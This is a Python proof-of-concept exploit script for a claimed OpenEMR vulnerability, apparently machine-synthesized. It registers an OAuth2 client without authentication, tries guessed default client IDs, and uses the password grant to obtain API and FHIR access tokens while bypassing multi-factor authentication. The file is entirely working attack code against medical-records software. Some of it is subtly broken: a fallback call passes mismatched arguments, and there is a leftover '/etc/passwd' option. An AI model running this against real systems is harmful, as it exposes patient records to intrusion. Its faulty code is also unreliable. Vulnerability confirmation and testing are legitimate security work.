#!/usr/bin/env python3
"""
CVE-2026-67611 - OpenEMR OAuth2 Password Grant MFA Bypass
Synthesized PoC - Confirm-only (no destructive actions)

This PoC demonstrates the authentication bypass by:
1. Fetching SMART configuration to discover OAuth2 endpoints
2. Registering a dynamic OAuth2 client (unauthenticated)
3. Using password grant to obtain access token (bypasses MFA)
4. Confirming by checking for access_token in response

Exit codes:
  0 - Vulnerability confirmed (access_token obtained)
  2 - Logic/confirmation failure
  3 - Environment/connection error
"""

import argparse
import sys
import json
import urllib.parse
import requests
from requests.exceptions import RequestException


def get_smart_config(base_url, timeout=30):
    url = urllib.parse.urljoin(base_url, "/.well-known/smart-configuration")
    try:
        resp = requests.get(url, timeout=timeout, verify=False)
        resp.raise_for_status()
        return resp.json()
    except RequestException as e:
        print(f"[!] Failed to fetch SMART config: {e}", file=sys.stderr)
        return {}
    except json.JSONDecodeError:
        print("[!] Invalid JSON in SMART config response", file=sys.stderr)
        return {}


def register_client(base_url, site, timeout=30):
    url = urllib.parse.urljoin(base_url, f"/oauth2/{site}/registration")
    
    payload = {
        "application_type": "native",
        "redirect_uris": ["http://localhost"],
        "client_name": "cve_2026_67611_poc",
        "token_endpoint_auth_method": "client_secret_post",
        "grant_types": ["password", "refresh_token"],
        "response_types": ["token"],
        "scope": "openid api:oemr api:fhir"
    }
    
    headers = {"Content-Type": "application/json"}
    
    try:
        resp = requests.post(url, json=payload, headers=headers, timeout=timeout, verify=False)
        if resp.status_code in (200, 201):
            data = resp.json()
            client_id = data.get("client_id", "")
            client_secret = data.get("client_secret", "")
            if client_id:
                print(f"[+] Registered client_id: {client_id}")
                print(f"[+] Registered client_secret: {client_secret[:20]}..." if client_secret else "[*] Public client (no secret)")
                return client_id, client_secret
            else:
                print("[!] Registration succeeded but no client_id in response", file=sys.stderr)
                print(f"Response: {resp.text[:500]}", file=sys.stderr)
                return None, None
        else:
            print(f"[!] Client registration failed: HTTP {resp.status_code}", file=sys.stderr)
            print(f"Response: {resp.text[:500]}", file=sys.stderr)
            return None, None
    except RequestException as e:
        print(f"[!] Client registration error: {e}", file=sys.stderr)
        return None, None
    except json.JSONDecodeError:
        print("[!] Invalid JSON in registration response", file=sys.stderr)
        return "", ""


def try_default_clients(base_url, site, username, password, timeout=30):
    """Try common default client IDs that may already exist in OpenEMR"""
    default_clients = [
        "oemrtest",
        "openemr",
        "default",
        "api",
        "fhir"
    ]
    
    for client_id in default_clients:
        print(f"[*] Trying default client_id: {client_id}")
        result = password_grant(base_url, site, client_id, "", username, password, timeout)
        if result.get("access_token"):
            return client_id, result
    return None, {}


def password_grant(base_url, site, client_id, client_secret, username, password, timeout=30):
    url = urllib.parse.urljoin(base_url, f"/oauth2/{site}/token")
    
    payload = {
        "grant_type": "password",
        "client_id": client_id,
        "username": username,
        "password": password,
        "user_role": "users",
        "scope": "openid api:oemr api:fhir"
    }
    
    headers = {"Content-Type": "application/x-www-form-urlencoded"}
    
    try:
        resp = requests.post(url, data=payload, headers=headers, timeout=timeout, verify=False)
        print(f"[*] Token endpoint response status: {resp.status_code}")
        
        try:
            return resp.json()
        except json.JSONDecodeError:
            return {"raw_response": resp.text}
    except RequestException as e:
        print(f"[!] Token request error: {e}", file=sys.stderr)
        return {}


def main():
    parser = argparse.ArgumentParser(
        description="CVE-2026-67611 - OpenEMR OAuth2 Password Grant MFA Bypass PoC"
    )
    parser.add_argument("-t", "--target", default="http://localhost:8083/openemr", help="OpenEMR base URL")
    parser.add_argument("-u", "--user", default="admin", help="OpenEMR username")
    parser.add_argument("-P", "--password", default="pass", help="OpenEMR password")
    parser.add_argument("--site", default="default", help="OpenEMR site ID")
    parser.add_argument("-f", "--probe-file", default="/etc/passwd", help="Unused for this CVE")
    parser.add_argument("--timeout", type=int, default=30, help="Request timeout")
    
    args = parser.parse_args()
    
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
    
    base_url = args.target.rstrip("/")
    
    print(f"[*] Target: {base_url}")
    print(f"[*] Site: {args.site}")
    print(f"[*] Username: {args.user}")
    print()
    
    print("[*] Step 1: Fetching SMART configuration...")
    smart_config = get_smart_config(base_url, args.timeout)
    if smart_config:
        print(f"[+] SMART config retrieved")
    else:
        print("[!] SMART config not available, using default endpoints")
    print()
    
    print("[*] Step 2: Registering dynamic OAuth2 client...")
    client_id, client_secret = register_client(base_url, args.site, args.timeout)
    client_secret = client_secret or ""
    token_response = {}
    
    if not client_id:
        print("[!] Dynamic registration failed, trying default client IDs...")
        client_id, token_response = try_default_clients(
            base_url, args.site, args.user, args.password, args.timeout
        )
        if token_response.get("access_token"):
            print(f"[+] Found working client_id: {client_id}")
        elif not client_id:
            # Last resort - try with no client_id or empty string
            print("[*] Trying password grant without client_id...")
            client_id = ""
            token_response = password_grant(base_url, args.site, client_id,
                                            args.user, args.password, args.timeout)
    print()
    
    print("[*] Step 3: Using password grant to obtain access token (MFA bypass)...")
    token_response = password_grant(base_url, args.site, client_id, client_secret,
                                    args.user, args.password, args.timeout)
    print()
    
    print("[*] Token Response:")
    print(json.dumps(token_response, indent=2))
    print()
    
    access_token = token_response.get("access_token", "")
    token_type = token_response.get("token_type", "")
    
    if access_token:
        print("[+] CONFIRMED: access_token obtained via password grant")
        print(f"[+] Token type: {token_type}")
        print(f"[+] Access token (truncated): {access_token[:50]}...")
        print()
        print("[+] CVE-2026-67611: MFA bypass successful")
        sys.exit(0)
    
    error = token_response.get("error", "")
    error_desc = token_response.get("error_description", "")
    
    if error:
        print(f"[-] OAuth2 error: {error}")
        if error_desc:
            print(f"[-] Description: {error_desc}")
        sys.exit(2)
    
    print("[-] No access_token in response - vulnerability not confirmed")
    sys.exit(2)


if __name__ == "__main__":
    main()
